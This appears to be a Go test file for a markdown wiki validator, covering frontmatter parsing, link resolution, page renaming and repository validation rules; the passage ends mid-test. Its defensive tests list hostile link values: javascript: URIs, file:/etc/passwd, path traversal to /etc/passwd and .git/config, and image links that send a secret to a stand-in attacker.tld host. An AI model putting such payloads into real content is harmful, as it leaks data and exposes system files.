package markdown

import (
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/chhamilton/lectern/internal/schema"
)

func TestNormAliasAndPageAliases(t *testing.T) {
	if got := NormAlias("  PostgreSQL__MVCC  Cafe\u0301  -- "); got != "postgresql-mvcc-café" {
		t.Fatalf("NormAlias mismatch: got %q", got)
	}
	if got := NormAlias("   "); got != "" {
		t.Fatalf("expected empty alias, got %q", got)
	}
	if got := FileStem("wiki/concepts/my-page.md"); got != "my-page" {
		t.Fatalf("FileStem mismatch: got %q", got)
	}
	aliases := PageAliases("wiki/concepts/mvcc.md", "MVCC", []string{"mvcc", "Multi Version", "  "})
	want := []string{"mvcc", "multi-version"}
	if !slices.Equal(aliases, want) {
		t.Fatalf("PageAliases = %v, want %v", aliases, want)
	}
}

func TestFrontmatterSplitDecodeCanonicalize(t *testing.T) {
	raw := []byte("---\r\ntitle: \"Demo\"\r\n---\r\n# Demo\n")
	fmRaw, body, off, err := SplitFrontmatter(raw)
	if err != nil {
		t.Fatalf("SplitFrontmatter CRLF failed: %v", err)
	}
	if string(fmRaw) != "title: \"Demo\"\r\n" || string(body) != "# Demo\n" || off != len(raw)-len(body) {
		t.Fatalf("unexpected split: fm=%q body=%q off=%d", fmRaw, body, off)
	}

	if _, _, _, err := SplitFrontmatter([]byte("# No FM\n")); err == nil {
		t.Fatal("expected missing opening delimiter error")
	}
	if _, _, _, err := SplitFrontmatter([]byte("---\ntitle: A\n")); err == nil {
		t.Fatal("expected missing closing delimiter error")
	}
	if _, _, err := DecodeWikiFrontmatter([]byte("title: [\n")); err == nil {
		t.Fatal("expected YAML parse error")
	}
	if _, _, err := DecodeWikiFrontmatter([]byte("- a\n- b\n")); err == nil {
		t.Fatal("expected mapping error")
	}
	if _, _, err := DecodeWikiFrontmatter([]byte("unknown: 1\n")); err == nil {
		t.Fatal("expected unknown field error")
	}
	if _, _, err := DecodeWikiFrontmatter([]byte("title: A\n---\ntitle: B\n")); err == nil {
		t.Fatal("expected multi-doc error")
	}
	if _, err := DecodeRawFrontmatter([]byte("bad: 1\n")); err == nil {
		t.Fatal("expected raw unknown field error")
	}
	if _, err := DecodeRawFrontmatter([]byte("title: A\n---\ntitle: B\n")); err == nil {
		t.Fatal("expected raw multi-doc error")
	}
	if _, err := CanonicalizeWikiFrontmatter(nil); err == nil {
		t.Fatal("expected nil error")
	}
	if _, err := CanonicalizeRawFrontmatter(nil); err == nil {
		t.Fatal("expected nil error for raw frontmatter")
	}
	rawCanon, err := CanonicalizeRawFrontmatter(&RawFrontmatter{
		BlobMime:    " application/pdf ",
		BlobSHA256:  " " + strings.Repeat("A", 64) + " ",
		IngestedAt:  " 2026-12-30T10:00:00Z ",
		SourceURI:   " https://example.org/p ",
		SubmittedBy: " owner ",
		Title:       " Raw Doc ",
		TrustLevel:  " owner_trusted ",
	})
	if err != nil {
		t.Fatalf("CanonicalizeRawFrontmatter failed: %v", err)
	}
	rawFMBytes, _, _, err := SplitFrontmatter(rawCanon)
	if err != nil {
		t.Fatal(err)
	}
	decodedRaw, err := DecodeRawFrontmatter(rawFMBytes)
	if err != nil || decodedRaw.BlobSHA256 != strings.Repeat("a", 64) || decodedRaw.Title != "Raw Doc" {
		t.Fatalf("unexpected decoded raw frontmatter: %+v (%v)", decodedRaw, err)
	}

	canon, err := CanonicalizeWikiFrontmatter(&WikiFrontmatter{
		Title:   " My Title ",
		Type:    "concept",
		Status:  "active",
		Created: "2026-12-30",
		Updated: "2026-12-30",
		Summary: " Summary. ",
		Aliases: []string{"zeta", "alpha", "zeta", " "},
		Tags:    []string{"DB", "acid", "db"},
		Sources: []string{"../../raw/2026/12/a.md", "../../raw/2026/12/a.md"},
	})
	if err != nil {
		t.Fatalf("CanonicalizeWikiFrontmatter failed: %v", err)
	}
	fmRaw2, _, _, err := SplitFrontmatter(canon)
	if err != nil {
		t.Fatal(err)
	}
	fm, keys, err := DecodeWikiFrontmatter(fmRaw2)
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(keys, CanonicalWikiKeyOrder) {
		t.Fatalf("keys = %v, want %v", keys, CanonicalWikiKeyOrder)
	}
	if !slices.Equal(fm.Aliases, []string{"alpha", "zeta"}) || !slices.Equal(fm.Tags, []string{"acid", "db"}) || len(fm.Sources) != 1 {
		t.Fatalf("unexpected canonical lists: %+v", fm)
	}
}

func TestClassifyAndResolveAndRelativeLinks(t *testing.T) {
	good := []struct {
		src  string
		dest string
		kind LinkKind
		path string
		frag string
	}{
		{"wiki/concepts/a.md", "../entities/pg.md#vacuum", LinkKindWiki, "wiki/entities/pg.md", "vacuum"},
		{"wiki/concepts/a.md", "../../raw/2026/12/s.md", LinkKindRaw, "raw/2026/12/s.md", ""},
		{"wiki/concepts/a.md", "#local", LinkKindAnchor, "wiki/concepts/a.md", "local"},
		{"wiki/concepts/a.md", "https://example.org/doc", LinkKindExternal, "", ""},
		{"wiki/concepts/a.md", "mailto:test@example.org", LinkKindExternal, "", ""},
	}
	for _, tc := range good {
		res, err := ClassifyAndResolveLink(tc.src, tc.dest)
		if err != nil {
			t.Fatalf("unexpected error for %q: %v", tc.dest, err)
		}
		if res.Kind != tc.kind || res.CanonicalPath != tc.path || res.Fragment != tc.frag {
			t.Fatalf("%q => %+v, want kind=%s path=%s frag=%s", tc.dest, res, tc.kind, tc.path, tc.frag)
		}
	}

	bad := []string{
		"",
		"javascript:alert(1)",
		"data:text/html,<script>",
		"vbscript:msgbox(1)",
		"ftp://example.org/file",
		"file:/etc/passwd",
		"blob:https://example.org/550e8400",
		"tel:+15551234567",
		"about:blank",
		"http:relative-no-slashes",
		"https://example.org/evil\x07bell",
		"../entities/colon:name.md",
		`..\entities\pg.md`,
		"/etc/passwd",
		"../../../etc/passwd",
		"../../.git/config",
		"../../schema/SCHEMA.md",
		"../../other/file.md",
	}
	for _, dest := range bad {
		if _, err := ClassifyAndResolveLink("wiki/concepts/a.md", dest); err == nil {
			t.Errorf("expected error for forbidden/invalid link %q", dest)
		}
	}

	if got := RelativeLinkPath("wiki/concepts/a.md", "wiki/hubs/db.md", "intro"); got != "../hubs/db.md#intro" {
		t.Fatalf("RelativeLinkPath = %q", got)
	}
	if got := RelativeLinkPath("wiki/indices/entities.md", "wiki/entities/foo.md", ""); got != "../entities/foo.md" {
		t.Fatalf("RelativeLinkPath = %q", got)
	}
	if got := RelativeLinkPath("wiki/concepts/a.md", "wiki/concepts/a.md", ""); got != "a.md" {
		t.Fatalf("RelativeLinkPath same-file = %q", got)
	}
}

func TestScannerMaskingAndGFMTableLinks(t *testing.T) {
	body := []byte(strings.Join([]string{
		"# Title",
		"",
		"Inline `[fake](../entities/nope.md)` and <a href=\"../entities/nope2.md\">raw</a>.",
		"",
		"```markdown",
		"[fenced](../entities/fenced.md)",
		"```",
		"",
		"```",
		"```",
		"",
		"    [indented](../entities/indented.md)",
		"",
		"<div>",
		"[html](../entities/html.md)",
		"</div>",
		"",
		"| Name | Ref |",
		"| :--- | :--- |",
		"| Row | [PG](../entities/pg.md#mvcc) |",
		"| Angle | [Doc](<../concepts/my (doc).md#sec>) |",
		"| Img | ![alt](https://attacker.tld/x.png) |",
		"| Title | [T](../concepts/b.md \"My Title\") |",
		"| Parens | [P](../concepts/fn(1).md) |",
		"| Nested | [[Inner] Text](../concepts/nested.md) |",
		"",
		"[ref]: ../entities/ref-target.md",
		"[ref2]: <../entities/ref-angle.md>",
	}, "\n") + "\n")

	links, refDefs := ScanInlineLinks(body, 0)
	var dests []string
	for _, l := range links {
		dests = append(dests, l.RawDest)
		if string(body[l.DestStart:l.DestEnd]) != l.RawDest {
			t.Errorf("span offset mismatch: body[%d:%d]=%q want %q", l.DestStart, l.DestEnd, body[l.DestStart:l.DestEnd], l.RawDest)
		}
	}
	wantDests := []string{
		"../entities/pg.md#mvcc",
		"../concepts/my (doc).md#sec",
		"https://attacker.tld/x.png",
		"../concepts/b.md",
		"../concepts/fn(1).md",
		"../concepts/nested.md",
	}
	if !slices.Equal(dests, wantDests) {
		t.Fatalf("scanned dests = %v, want %v", dests, wantDests)
	}
	if len(refDefs) != 2 || refDefs[0].RawDest != "../entities/ref-target.md" || refDefs[1].RawDest != "../entities/ref-angle.md" {
		t.Fatalf("unexpected refDefs: %+v", refDefs)
	}
	if got, _ := ScanInlineLinks(nil, 0); got != nil {
		t.Fatalf("expected nil for empty body")
	}
}

func makeWikiPage(t *testing.T, fm WikiFrontmatter, body string) []byte {
	t.Helper()
	hdr, err := CanonicalizeWikiFrontmatter(&fm)
	if err != nil {
		t.Fatal(err)
	}
	return append(hdr, []byte(body)...)
}

func writeFile(t *testing.T, root, rel string, data []byte) {
	t.Helper()
	abs := filepath.Join(root, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(abs), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(abs, data, 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestValidateRepoAllRules(t *testing.T) {
	repo := t.TempDir()
	blobs := t.TempDir()
	pol := schema.DefaultPolicy()

	// Valid raw file + valid blob.
	blobBytes := []byte("hello archival blob")
	blobHash := SHA256Hex(blobBytes)
	writeFile(t, blobs, filepath.ToSlash(filepath.Join("sha256", blobHash[:2], blobHash[2:4], blobHash)), blobBytes)

	rawValid := "---\nblob_mime: text/plain\nblob_sha256: " + blobHash + "\ningested_at: 2026-12-30T10:00:00Z\nsource_uri: https://example.org\nsubmitted_by: owner\ntitle: Source One\ntrust_level: external_untrusted\n---\nBody.\n"
	writeFile(t, repo, "raw/2026/12/src--11111111.md", []byte(rawValid))

	// Valid hub page (exempt from line limit, approved dir wiki/hubs/).
	hubBody := "# Databases Hub\n\n" + strings.Repeat("line\n", 810)
	writeFile(t, repo, "wiki/hubs/databases.md", makeWikiPage(t, WikiFrontmatter{
		Aliases: []string{"db-hub"},
		Created: "2026-12-30",
		Sources: []string{"../../raw/2026/12/src--11111111.md"},
		Status:  "active",
		Summary: "Hub for databases.",
		Tags:    []string{"databases"},
		Title:   "Databases Hub",
		Type:    "hub",
		Updated: "2026-12-30",
	}, hubBody))

	// Valid entity page with red link warning.
	writeFile(t, repo, "wiki/entities/postgres.md", makeWikiPage(t, WikiFrontmatter{
		Aliases: []string{"pg"},
		Created: "2026-12-30",
		Sources: []string{"../../raw/2026/12/src--11111111.md"},
		Status:  "active",
		Summary: "PostgreSQL RDBMS.",
		Tags:    []string{"databases"},
		Title:   "PostgreSQL",
		Type:    "entity",
		Updated: "2026-12-30",
	}, "# PostgreSQL\n\nSee [Missing](../concepts/missing-red-link.md).\n"))

	// Generated file must be ignored by validation.
	writeFile(t, repo, "wiki/index.md", []byte("# Wiki Index\n"))

	diags, err := ValidateRepo(repo, blobs, pol)
	if err != nil {
		t.Fatalf("ValidateRepo failed: %v", err)
	}
	if HasErrors(diags) {
		t.Fatalf("expected zero errors on valid repo, got: %+v", diags)
	}
	if len(diags) != 1 || diags[0].RuleID != "T1-LINKS" || diags[0].Severity != SeverityWarn {
		t.Fatalf("expected 1 red-link warning, got: %+v", diags)
	}

	// Inject violations across every Tier 1 rule.
	writeFile(t, repo, "raw/2026/12/bad-blob.md", []byte("---\nblob_sha256: "+strings.Repeat("a", 64)+"\ningested_at: 2026-12-30T10:00:00Z\nsubmitted_by: owner\ntitle: Bad\ntrust_level: bogus\n---\n"))
	writeFile(t, repo, "wiki/concepts/Bad_Slug.md", makeWikiPage(t, WikiFrontmatter{
		Aliases: []string{"pg"}, // collides cross-subdir with wiki/entities/postgres.md
		Created: "bad-date",
		Sources: []string{"../../raw/2026/12/missing.md"},
		Status:  "active",
		Summary: "",
		Tags:    []string{"BadTag"},
		Title:   "Bad Concept",
		Type:    "concept",
		Updated: "2026-12-30",
	}, "# Wrong Title\n\n#### Skipped\n\n![evil](https://attacker.tld/leak.png)\n\n[r]: ../entities/postgres.md\n\n"+strings.Repeat("x\n", 810)))

	// Unsorted keys & unsorted aliases/tags + extra H1 + broken raw link.
	writeFile(t, repo, "wiki/concepts/unsorted.md", []byte("---\ntitle: Unsorted\ntype: concept\nstatus: active\ncreated: 2026-12-30\nupdated: 2026-12-30\naliases:\n  - z\n  - a\ntags:\n  - z\n  - a\nsources:\n  - ../../raw/2026/12/src--11111111.md\nsummary: Test\n---\n# Unsorted\n# Second\n[raw](../../raw/2026/12/nope.md)\n"+strings.Repeat("w\n", 360)))

	// Repo-wide ValidateRepo catches all 7 content/schema Tier 1 rules across all files.
	repoDiags, err := ValidateRepo(repo, blobs, pol)
	if err != nil {
		t.Fatal(err)
	}
	repoRules := make(map[string]bool)
	for _, d := range repoDiags {
		repoRules[d.RuleID] = true
	}
	for _, want := range []string{"T1-FM-SCHEMA", "T1-SLUG", "T1-ALIAS-UNIQ", "T1-HEADING", "T1-LINKS", "T1-RAW-BLOB", "T1-SIZE"} {
		if !repoRules[want] {
			t.Errorf("ValidateRepo expected diagnostic rule %s, got rules=%v", want, repoRules)
		}
	}

	// Worker role path violations, T1-DELETE check, and scoped touched-file diagnostics.
	delDiags, err := ValidateWorktreeChanges(ValidateChangesOpts{
		RepoRoot:  repo,
		BlobsRoot: blobs,
		Policy:    pol,
		Modified: []string{
			"raw/2026/12/src--11111111.md", "schema/SCHEMA.md", "wiki/index.md", ".git/config", "wiki/bad/dir/x.md",
			"raw/2026/12/bad-blob.md", "wiki/concepts/Bad_Slug.md", "wiki/concepts/unsorted.md",
		},
		Deleted: []DeleteCheck{
			{Path: "raw/2026/12/src--11111111.md"},
			{Path: "wiki/entities/postgres.md", ReplacedByPaths: []string{"wiki/hubs/databases.md", "wiki/concepts/does-not-exist.md"}, OriginalSources: []string{"raw/2026/12/unretained.md"}},
		},
		EnforceRoles: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	gotRules := make(map[string]bool)
	for _, d := range delDiags {
		gotRules[d.RuleID] = true
	}
	for _, want := range []string{"T1-PATH", "T1-FM-SCHEMA", "T1-SLUG", "T1-ALIAS-UNIQ", "T1-HEADING", "T1-LINKS", "T1-RAW-BLOB", "T1-SIZE", "T1-DELETE"} {
		if !gotRules[want] {
			t.Errorf("expected diagnostic rule %s, got rules=%v", want, gotRules)
		}
	}
}

func TestRenamePageRewritesTablesFragmentsAndSources(t *testing.T) {
	repo := t.TempDir()
	pol := schema.DefaultPolicy()

	writeFile(t, repo, "raw/2026/12/src--11111111.md", []byte("---\ningested_at: 2026-12-30T10:00:00Z\nsubmitted_by: owner\ntitle: Src\ntrust_level: owner_trusted\n---\nSource text.\n"))
	writeFile(t, repo, "wiki/concepts/old-topic.md", makeWikiPage(t, WikiFrontmatter{
		Aliases: []string{"ot"},
		Created: "2026-12-30",
		Sources: []string{"../../raw/2026/12/src--11111111.md"},
		Status:  "active",
		Summary: "Old topic.",
		Tags:    []string{"core"},
		Title:   "Old Topic",
		Type:    "concept",
		Updated: "2026-12-30",
	}, "# Old Topic\n\nSee [Other](../entities/other.md#details) and [Self](old-topic.md#top).\n"))

	otherContent := makeWikiPage(t, WikiFrontmatter{
		Aliases: []string{},
		Created: "2026-12-30",
		Sources: []string{"../../raw/2026/12/src--11111111.md"},
		Status:  "active",
		Summary: "Other page.",
		Tags:    []string{"core"},
		Title:   "Other",
		Type:    "entity",
		Updated: "2026-12-30",
	}, "# Other\n\n| Item | Link |\n| :--- | :--- |\n| One | [Old](../concepts/old-topic.md#sec) |\n| Code | `[Ignore](../concepts/old-topic.md)` |\n\nProse [Old again](../concepts/old-topic.md).\n")
	writeFile(t, repo, "wiki/entities/other.md", otherContent)

	res, err := RenamePage(repo, "wiki/concepts/old-topic.md", "wiki/hubs/new-topic.md", pol)
	if err != nil {
		t.Fatalf("RenamePage failed: %v", err)
	}
	if res.RewrittenRefs < 3 || len(res.UpdatedFiles) != 2 {
		t.Fatalf("unexpected rename result: %+v", res)
	}

	// Verify old file removed and new file exists with updated self link.
	if _, err := os.Stat(filepath.Join(repo, "wiki/concepts/old-topic.md")); !os.IsNotExist(err) {
		t.Fatal("old file should be removed")
	}
	newBytes, err := os.ReadFile(filepath.Join(repo, "wiki/hubs/new-topic.md"))
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(newBytes), "[Self](new-topic.md#top)") {
		t.Fatalf("expected rewritten self link, got:\n%s", newBytes)
	}
	if !strings.Contains(string(newBytes), "type: hub\n") {
		t.Fatalf("expected cross-dir rename to update frontmatter type to hub, got:\n%s", newBytes)
	}
	if diags, verr := ValidateRepo(repo, "", pol); verr != nil || HasErrors(diags) {
		t.Fatalf("expected post-rename repo to pass ValidateRepo cleanly, got diags=%+v err=%v", diags, verr)
	}

	// Verify GFM table cell link & fragment updated, inline code left untouched.
	otherUpdated, err := os.ReadFile(filepath.Join(repo, "wiki/entities/other.md"))
	if err != nil {
		t.Fatal(err)
	}
	s := string(otherUpdated)
	if !strings.Contains(s, "| One | [Old](../hubs/new-topic.md#sec) |") {
		t.Fatalf("GFM table link not rewritten:\n%s", s)
	}
	if !strings.Contains(s, "`[Ignore](../concepts/old-topic.md)`") {
		t.Fatalf("inline code link should not be rewritten:\n%s", s)
	}
	if !strings.Contains(s, "Prose [Old again](../hubs/new-topic.md).") {
		t.Fatalf("prose link not rewritten:\n%s", s)
	}

	// Error cases.
	if _, err := RenamePage(repo, "raw/2026/12/src--11111111.md", "wiki/hubs/x.md", pol); err == nil {
		t.Fatal("expected error renaming raw/")
	}
	if _, err := RenamePage(repo, "wiki/hubs/new-topic.md", "wiki/hubs/new-topic.md", pol); err == nil {
		t.Fatal("expected error renaming to same path")
	}
	if _, err := RenamePage(repo, "wiki/hubs/new-topic.md", "wiki/hubs/Bad.md", pol); err == nil {
		t.Fatal("expected error renaming to invalid slug")
	}
	if _, err := RenamePage(repo, "wiki/hubs/new-topic.md", "wiki/entities/other.md", pol); err == nil {
		t.Fatal("expected error renaming over existing destination")
	}
}

func TestParserScannerAndValidationEdgeCases(t *testing.T) {
	// Parse page with code span, fenced block, soft/hard breaks, and no trailing newline.
	pg, err := ParseWikiPage("wiki/concepts/code.md", makeWikiPage(t, WikiFrontmatter{
		Aliases: []string{},
		Created: "2026-12-30",
		Sources: []string{"../../raw/2026/12/src--11111111.md"},
		Status:  "active",
		Summary: "Code test.",
		Tags:    []string{"go"},
		Title:   "Code Test",
		Type:    "concept",
		Updated: "2026-12-30",
	}, "# Code `Test`\n\nUse `fmt.Println` here.\nLine two  \nLine three\n\n```go\nvar x = 1\n```\n\n- item one"))
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(pg.PlainText, "fmt.Println") || !strings.Contains(pg.PlainText, "var x = 1") || pg.WordCount == 0 {
		t.Fatalf("unexpected plain text: %q", pg.PlainText)
	}
	if countLines(nil) != 0 {
		t.Fatal("expected 0 lines for nil")
	}

	// Scanner edge cases: escaped brackets, inline code in link text, bare '<', unclosed fence/bracket, titles.
	tricky := []byte(strings.Join([]string{
		`Escaped \[not a link](../entities/no.md) and a < b.`,
		`[` + "`code`" + ` label](../entities/ok.md 'single title')`,
		`[paren title](../entities/ok2.md (paren))`,
		`[empty]() [unclosed](../entities/x.md`,
		`[bad angle](<../entities/unclosed`,
		`[escaped\](x)](../entities/e.md)`,
		"```",
		"[unclosed-fence](../entities/never.md)",
	}, "\n"))
	links, _ := ScanInlineLinks(tricky, 0)
	var dests []string
	for _, l := range links {
		dests = append(dests, l.RawDest)
	}
	if !slices.Contains(dests, "../entities/ok.md") || !slices.Contains(dests, "../entities/ok2.md") || !slices.Contains(dests, "../entities/e.md") {
		t.Fatalf("unexpected tricky scan dests: %v", dests)
	}
	if slices.Contains(dests, "../entities/never.md") || slices.Contains(dests, "../entities/no.md") {
		t.Fatalf("should skip escaped/fenced links: %v", dests)
	}

	// Non-raw sources, forbidden ref def, raw missing FM, bad raw SHA format, warnings-only HasErrors.
	if HasErrors([]Diagnostic{{RuleID: "T1-LINKS", Severity: SeverityWarn}}) {
		t.Fatal("warnings must not trigger HasErrors")
	}
	repo := t.TempDir()
	writeFile(t, repo, "raw/2026/12/nofm.md", []byte("plain without frontmatter\n"))
	writeFile(t, repo, "raw/2026/12/badsha.md", []byte("---\nblob_sha256: nothex\ningested_at: 2026-12-30T00:00:00Z\nsubmitted_by: owner\ntitle: Bad\ntrust_level: owner_trusted\n---\n"))
	writeFile(t, repo, "raw/2026/12/good.md", []byte("---\ningested_at: 2026-12-30T00:00:00Z\nsubmitted_by: owner\ntitle: Good\ntrust_level: owner_trusted\n---\n"))
	writeFile(t, repo, "wiki/concepts/edge.md", makeWikiPage(t, WikiFrontmatter{
		Aliases: []string{},
		Created: "2026-12-30",
		Sources: []string{"../entities/not-raw.md", "../../../escape.md"},
		Status:  "active",
		Summary: "Edge.",
		Tags:    []string{"edge"},
		Title:   "Edge",
		Type:    "concept",
		Updated: "2026-12-30",
	}, "# Edge\n\n[bad](javascript:alert(1))\n\n[ref]: javascript:alert(1)\n"))
	writeFile(t, repo, "wiki/concepts/nofm.md", []byte("# No Frontmatter\n"))

	diags, err := ValidateRepo(repo, t.TempDir(), schema.DefaultPolicy())
	if err != nil {
		t.Fatal(err)
	}
	rules := map[string]int{}
	for _, d := range diags {
		rules[d.RuleID]++
	}
	if rules["T1-FM-SCHEMA"] < 2 || rules["T1-RAW-BLOB"] < 1 || rules["T1-LINKS"] < 4 {
		t.Fatalf("unexpected edge diagnostics: %+v", diags)
	}
	// Rename inside same directory preserves exact frontmatter header bytes.
	writeFile(t, repo, "wiki/concepts/a-src.md", makeWikiPage(t, WikiFrontmatter{
		Aliases: []string{},
		Created: "2026-12-30",
		Sources: []string{"../../raw/2026/12/good.md"},
		Status:  "active",
		Summary: "Same dir rename.",
		Tags:    []string{"edge"},
		Title:   "A Src",
		Type:    "concept",
		Updated: "2026-12-30",
	}, "# A Src\n\nSee [Raw](../../raw/2026/12/good.md).\n"))
	if _, err := RenamePage(repo, "wiki/concepts/a-src.md", "wiki/concepts/b-dst.md", schema.DefaultPolicy()); err != nil {
		t.Fatalf("same-dir rename failed: %v", err)
	}
}

func TestCritiqueM1AuditRegressions(t *testing.T) {
	pol := schema.DefaultPolicy()

	// 1. M1-P0-1: <x ![exfil]... >, reference-style images ![exfil][1], and raw HTML <img>/<div> must all fail T1-LINKS.
	vectors := []struct {
		name string
		body string
	}{
		{"fake-tag-differential", "# V\n\n<x ![exfil](https://attacker.tld/leak.png) [xss](javascript:alert(1)) [trav](../../../etc/passwd) >\n"},
		{"reference-image", "# V\n\n![exfil][1]\n\n[1]: https://attacker.tld/?secret=leaked\n"},
		{"shortcut-image", "# V\n\n![exfil]\n\n[exfil]: https://attacker.tld/s.png\n"},
		{"internal-md-image", "# V\n\n![bad](../concepts/other.md)\n"},
		{"raw-html-inline-img", "# V\n\nHello <img src=\"https://attacker.tld/b.png\"> world.\n"},
		{"raw-html-block", "# V\n\n<div>\n<img src=\"https://attacker.tld/b.png\">\n</div>\n"},
		{"single-slash-file-scheme", "# V\n\n[passwd](file:/etc/passwd)\n"},
	}
	for _, tc := range vectors {
		t.Run(tc.name, func(t *testing.T) {
			repo := t.TempDir()
			writeFile(t, repo, "raw/2026/12/src.md", []byte("---\ningested_at: 2026-12-30T10:00:00Z\nsubmitted_by: owner\ntitle: Src\ntrust_level: owner_trusted\n---\n"))
			writeFile(t, repo, "wiki/concepts/v.md", makeWikiPage(t, WikiFrontmatter{
				Aliases: []string{}, Created: "2026-12-30", Sources: []string{"../../raw/2026/12/src.md"},
				Status: "active", Summary: "S", Tags: []string{"sec"}, Title: "V", Type: "concept", Updated: "2026-12-30",
			}, tc.body))
			diags, err := ValidateRepo(repo, "", pol)
			if err != nil {
				t.Fatal(err)
			}
			if !HasErrors(diags) || diags[0].RuleID != "T1-LINKS" {
				t.Fatalf("vector %s bypassed T1-LINKS: diags=%+v", tc.name, diags)
			}
		})
	}

	// Valid email & HTTPS autolinks pass T1-LINKS.
	{
		repo := t.TempDir()
		writeFile(t, repo, "wiki/concepts/auto.md", makeWikiPage(t, WikiFrontmatter{
			Aliases: []string{}, Created: "2026-12-30", Sources: []string{},
			Status: "stub", Summary: "Autolinks", Tags: []string{"sec"}, Title: "Auto", Type: "concept", Updated: "2026-12-30",
		}, "# Auto\n\nContact <ops@example.org> or <https://example.org/docs>.\n"))
		diags, err := ValidateRepo(repo, "", pol)
		if err != nil || HasErrors(diags) {
			t.Fatalf("expected valid autolinks to pass, got %+v (%v)", diags, err)
		}
		// Cross-directory rename on a stub page (sources: []) must still update type: hub.
		if _, err := RenamePage(repo, "wiki/concepts/auto.md", "wiki/hubs/auto.md", pol); err != nil {
			t.Fatalf("stub cross-dir rename failed: %v", err)
		}
		if diags, err := ValidateRepo(repo, "", pol); err != nil || HasErrors(diags) {
			t.Fatalf("expected renamed stub hub to pass directory<->type check, got %+v (%v)", diags, err)
		}
	}

	// 2. M1-P1-2: Directory <-> frontmatter type mismatch fails T1-FM-SCHEMA.
	{
		repo := t.TempDir()
		writeFile(t, repo, "wiki/hubs/mismatch.md", makeWikiPage(t, WikiFrontmatter{
			Aliases: []string{}, Created: "2026-12-30", Sources: []string{},
			Status: "stub", Summary: "Wrong type", Tags: []string{"t"}, Title: "Mismatch", Type: "concept", Updated: "2026-12-30",
		}, "# Mismatch\n"))
		diags, err := ValidateRepo(repo, "", pol)
		if err != nil || !HasErrors(diags) || diags[0].RuleID != "T1-FM-SCHEMA" {
			t.Fatalf("expected T1-FM-SCHEMA on dir/type mismatch, got %+v (%v)", diags, err)
		}
	}

	// 3. M1-P0-3: Symlinked .md file is rejected with T1-PATH by ValidateRepo and RenamePage without following target.
	{
		repo := t.TempDir()
		secret := filepath.Join(t.TempDir(), "secret.env")
		_ = os.WriteFile(secret, []byte("SECRET=1\n"), 0o600)
		writeFile(t, repo, "wiki/concepts/real.md", makeWikiPage(t, WikiFrontmatter{
			Aliases: []string{}, Created: "2026-12-30", Sources: []string{},
			Status: "stub", Summary: "Real", Tags: []string{"t"}, Title: "Real", Type: "concept", Updated: "2026-12-30",
		}, "# Real\n"))
		symPath := filepath.Join(repo, "wiki/concepts/leak.md")
		if err := os.Symlink(secret, symPath); err != nil {
			t.Skipf("symlink unsupported: %v", err)
		}
		diags, err := ValidateRepo(repo, "", pol)
		if err != nil || !HasErrors(diags) {
			t.Fatalf("expected T1-PATH error on symlink, got %+v (%v)", diags, err)
		}
		foundT1Path := false
		for _, d := range diags {
			if d.RuleID == "T1-PATH" && d.Path == "wiki/concepts/leak.md" {
				foundT1Path = true
			}
		}
		if !foundT1Path {
			t.Fatalf("expected T1-PATH on wiki/concepts/leak.md, got %+v", diags)
		}
		if _, err := RenamePage(repo, "wiki/concepts/leak.md", "wiki/concepts/moved.md", pol); err == nil {
			t.Fatal("expected RenamePage to reject symlink source")
		}
		if _, err := RenamePage(repo, "wiki/concepts/real.md", "wiki/concepts/moved.md", pol); err == nil {
			t.Fatal("expected RenamePage to abort when repo contains symlink")
		}
	}

	// 4. M1-P1-3: T1-DELETE rejects missing OriginalSources when deleted file is already absent from disk.
	{
		repo := t.TempDir()
		writeFile(t, repo, "wiki/concepts/survivor.md", makeWikiPage(t, WikiFrontmatter{
			Aliases: []string{}, Created: "2026-12-30", Sources: []string{},
			Status: "stub", Summary: "Survivor", Tags: []string{"t"}, Title: "Survivor", Type: "concept", Updated: "2026-12-30",
		}, "# Survivor\n"))
		diags, err := ValidateWorktreeChanges(ValidateChangesOpts{
			RepoRoot: repo,
			Policy:   pol,
			Deleted: []DeleteCheck{
				{Path: "wiki/concepts/already-deleted.md", ReplacedByPaths: []string{"wiki/concepts/survivor.md"}},
			},
		})
		if err != nil || !HasErrors(diags) || diags[0].RuleID != "T1-DELETE" {
			t.Fatalf("expected T1-DELETE when OriginalSources is nil for already-deleted file, got %+v (%v)", diags, err)
		}
		// Explicit empty OriginalSources: []string{} (verified pre-delete stub) succeeds.
		diagsOK, err := ValidateWorktreeChanges(ValidateChangesOpts{
			RepoRoot: repo,
			Policy:   pol,
			Deleted: []DeleteCheck{
				{Path: "wiki/concepts/already-deleted.md", ReplacedByPaths: []string{"wiki/concepts/survivor.md"}, OriginalSources: []string{}},
			},
		})
		if err != nil || HasErrors(diagsOK) {
			t.Fatalf("expected verified empty OriginalSources to pass, got %+v (%v)", diagsOK, err)
		}
	}

	// 5. M1-P2-2: Raw path format, invalid RFC3339 ingested_at, and dangling blob_mime without blob_sha256.
	{
		repo := t.TempDir()
		writeFile(t, repo, "raw/flat.md", []byte("---\nblob_mime: application/pdf\ningested_at: not-a-timestamp\nsubmitted_by: owner\ntitle: Raw\ntrust_level: owner_trusted\n---\n"))
		diags, err := ValidateRepo(repo, "", pol)
		if err != nil {
			t.Fatal(err)
		}
		got := map[string]bool{}
		for _, d := range diags {
			got[d.RuleID] = true
		}
		if !got["T1-PATH"] || !got["T1-FM-SCHEMA"] || !got["T1-RAW-BLOB"] {
			t.Fatalf("expected T1-PATH, T1-FM-SCHEMA, and T1-RAW-BLOB on bad raw file, got %+v", diags)
		}
	}

	// 6. Filesystem helpers: CleanCanonicalPath, ReadRegularFile, and WriteFileAtomic symlink refusal.
	if got := CleanCanonicalPath("  /wiki\\concepts//a.md "); got != "wiki/concepts/a.md" {
		t.Fatalf("CleanCanonicalPath = %q", got)
	}
	if got := CleanCanonicalPath(" / "); got != "." {
		t.Fatalf("CleanCanonicalPath(/) = %q", got)
	}
	dir := t.TempDir()
	if _, err := ReadRegularFile(dir, "dir"); err == nil {
		t.Fatal("expected ReadRegularFile to reject directory")
	}
	realFile := filepath.Join(dir, "real.md")
	if err := WriteFileAtomic(realFile, []byte("ok\n")); err != nil {
		t.Fatalf("WriteFileAtomic failed: %v", err)
	}
	sym := filepath.Join(dir, "sym.md")
	if err := os.Symlink(realFile, sym); err == nil {
